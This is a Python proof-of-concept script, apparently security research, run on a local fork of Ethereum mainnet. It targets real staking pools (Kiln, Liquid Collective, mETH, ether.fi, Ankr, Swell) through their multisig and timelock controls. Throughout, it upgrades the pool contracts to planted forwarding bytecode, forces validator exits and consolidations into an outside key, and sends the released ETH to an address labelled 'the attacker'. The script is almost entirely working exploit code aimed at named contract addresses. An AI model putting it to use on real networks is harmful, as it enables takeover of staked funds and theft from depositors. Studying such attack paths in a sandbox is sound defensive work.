# other staking pools that are a withdrawal address: new code, then an exit and a merge request
from run import *

WR='0x00000961ef480eb55e80d19ad83579a64c007002'; CR='0x0000bbddc7ce488642fb579f8b00f3a590007251'; ST='0x'+'22'*20; X='0x'+'33'*19+'0e'
CODE='0x60403603604060003760006000604036036000602035600035 5af160235760006000fd5b60006000f3'.replace(' ','')
TG='958d1b2e82f60dca24da19ccd2ffaf3db7a4ef601140b27b437be181d150107e44'  # start of 46d3's target; the full key is read below
import re; TG=re.search(r'TG = hex"([0-9a-f]{96})"',open('../dval/Move.t.sol').read())[1]
f=Fork(BLK,8674)
def owners(m): o=f.sc(m,'getOwners()')[2:]; return ['0x'+o[128+64*i+24:192+64*i] for i in range(int(o[64:128],16))]
def load(m):
    ow=owners(m); I[m]=(int(f.sc(m,'getThreshold()'),16),ow)
    for o in ow: KD.setdefault(o,'eoa' if len(f.rpc('eth_getCode',[o,'latest']))<4 else 'contract')
def fee(c): return int(f.rpc('eth_call',[{'to':c,'data':'0x'},'latest']),16)
def orders(pods):
    for pod,pk in pods:
        for c,nm,d in((WR,'exit',pk+'0'*16),(CR,'merge into another validator',pk+TG)):
            fe=fee(c); x=f.tx(ST,pod,'0x'+c[2:].rjust(64,'0')+hex(fe)[2:].rjust(64,'0')+d,value=fe) if 'value' in Fork.tx.__code__.co_varnames else None
            L=[l for l in x.get('logs',[]) if l['address'].lower()==c]; print('     ',pod[:10],nm+':',x['ok'] or why(x),'| request logged by the system contract:',bool(L) and L[0]['data'][2:42]==pod[2:] and L[0]['data'][42:138]==pk,'| to',L[0]['data'][138:234][:16] if L and c==CR else '',flush=True)
        b=int(f.rpc('eth_getBalance',[pod,'latest']),16); f.rpc('anvil_setBalance',[pod,hex(b+32*10**18)]); a0=int(f.rpc('eth_getBalance',['0x'+'44'*20,'latest']),16); x=f.tx(ST,pod,'0x'+('44'*20).rjust(64,'0')+hex(b+32*10**18)[2:].rjust(64,'0')); print('     ETH that arrives in the pod (32 added, as an exit does; it held',b/1e18,') is sent to the attacker:',x['ok'] or why(x),(int(f.rpc('eth_getBalance',['0x'+'44'*20,'latest']),16)-a0)/1e18,flush=True)
def ctl(S,T,to,d):
    D=int(f.sc(T,'delay()'),16); eta=int(f.rpc('eth_getBlockByNumber',['latest',False])['timestamp'],16)+D+3600; ag='(address,uint256,string,bytes,uint256)'; print('   timelock',T,'wait',D); direct(S,T,cd('queueTransaction'+ag,(to,0,'',hb(d),eta)),'order'); e=cd('executeTransaction'+ag,(to,0,'',hb(d),eta)); x=r.ms(S,T,e); print('   run at once:',x['ok'] or why(x)); f.rpc('evm_increaseTime',[D+3700]); f.rpc('evm_mine',[]); x=r.ms(S,T,e); print('   run after the wait:',x['ok'] or why(x))
def loadall(m):
    load(m)
    for o in I[m][1]:
        if KD.get(o)=='contract' and o not in I and isinstance(f.sc(o,'getOwners()'),str): loadall(o)
PK=dict(l.split() for l in open('../dval/pk.txt'))
def ask(a): x=f.tx(ST,a,'0x'+WR[2:].rjust(64,'0')+'1'.rjust(64,'0')+PK[a]+'0'*16); L=[l for l in x.get('logs',[]) if l['address'].lower()==WR]; print('   before: a stranger asks for an exit: request made:',bool(L))
def direct(S,to,d,n): x=r.ms(S,to,d,short=True); print('  ',n+', one key short:',x['ok'] or why(x)); x=r.ms(S,to,d); print('  ',n+', all keys:',x['ok'] or why(x)); return x
def job(nm,S,go,pools):
    if sys.argv[1:] and nm not in sys.argv[1:]: return
    sn=f.rpc('evm_snapshot',[]); loadall(S); print('##',nm,'Safe',S,I[S][0],'of',len(I[S][1]),'plain keys used',len(keys(S)),'guard',f.rpc('eth_getStorageAt',[S,'0x4a204f620c8c5ccdca3fd54d003badd85ba500436a431f0cbda4f558c93c34c8','latest'])[-8:],flush=True)
    try: [ask(p) for p in pools]; go(S); orders([(p,PK[p]) for p in pools])
    except Exception as e: import traceback; print('FAILED',repr(e)[:300],traceback.format_exc()[-300:].replace(chr(10),' | '))
    f.rpc('evm_revert',[sn])
def tlock(S,T,to,d):
    D=int(f.sc(T,'getMinDelay()'),16); q=(to,0,hb(d),bytes(32),bytes(32)); print('   timelock',T,'wait',D); direct(S,T,cd('schedule(address,uint256,bytes,bytes32,bytes32,uint256)',q+(D,)),'order'); e=cd('execute(address,uint256,bytes,bytes32,bytes32)',q); x=r.ms(S,T,e); print('   run at once:',x['ok'] or why(x)); f.rpc('evm_increaseTime',[D]); f.rpc('evm_mine',[]); x=r.ms(S,T,e); print('   run after the wait:',x['ok'] or why(x))
ADS='0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103'
def pa(a): return '0x'+f.rpc('eth_getStorageAt',[a,ADS,'latest'])[-40:]
U1=lambda: cd('upgradeTo(address)',(X,))
A0='0x6be457e04092b28865e0cba84e3b2cfa0f871e67'; LC='0x0afd81862eea47322cf85db39d3d07e8a3c25154'; ME_='0xd4e11c28e04c0c2bf370b7a9989498b7ea02493f'; K1='0x3a11dfc18b6e54d88fd846eff967c0b9da3a7132'; K2='0x116ba62f273a0859b9b29bbe4adc310c749a5e9f'; EF='0x393387063500ae94da411af46febf5c379b096d8'; AN='0x67428de0680494e448f1a19d33c2022a51719348'; SW='0xb3d9cf8e163bbc840195a97e81f8a34e295b8f39'
try:
    r=Run(f); f.rpc('anvil_setCode',[X,CODE]); f.rpc('anvil_setBalance',[ST,hex(10**20)])
    job('0x6be457e0','0x2bb6304c9b7c96c41be6286cd586538caec104a5',lambda S: direct(S,pa(A0),cd('upgrade(address,address)',(A0,X)) if not isinstance(f.sc(pa(A0),'getProxyImplementation(address)',(A0,)),dict) else cd('upgradeAndCall(address,address,bytes)',(A0,X,b'')),'new code'),[A0])
    job('Kiln','0x418c1f1f83cf34c0ea8bcfce951c5d7531789754',lambda S: direct(S,'0x066b6c3fca9034395068eb9d442ee5041eac33dc',U1(),'new code for the hatcher'),[K1,K2])
    job('Liquid Collective','0x8ee3fc0bcd7b57429203751c5be5fdf1ab8409f3',lambda S: direct(S,LC,U1(),'new code'),[LC])
    job('mETH','0x4e59e778a0fb77fbb305637435c62faed9aed40f',lambda S: tlock(S,'0xc26016f1166be7b6c5611aab104122e0f6c2ace2',ME_,U1()),[ME_])
    job('ether.fi node','0xcdd57d11476c22d265722f68390b036f3da48c21',lambda S: tlock(S,'0x9f26d4c958fd811a1f59b01b86be7dffc9d20761','0x25e821b7197b146f7713c3b89b6a4d83516b912d',cd('upgradeEtherFiNode(address)',(X,))),[EF])
    job('Ankr','0xa3464e1b86ee6941a600f9f69c61a47322af918f',lambda S: direct(S,pa(AN),cd('upgrade(address,address)',(AN,X)),'new code'),[AN])
    job('Swell','0x20fdf47509c5efc0e1101e3ce443691781c17f90',lambda S: ctl(S,'0xba829003e6b5dd858fbed3945719939a6dc3073b',pa(SW),cd('upgrade(address,address)',(SW,X))),[SW])
finally: print('END'); f.close()
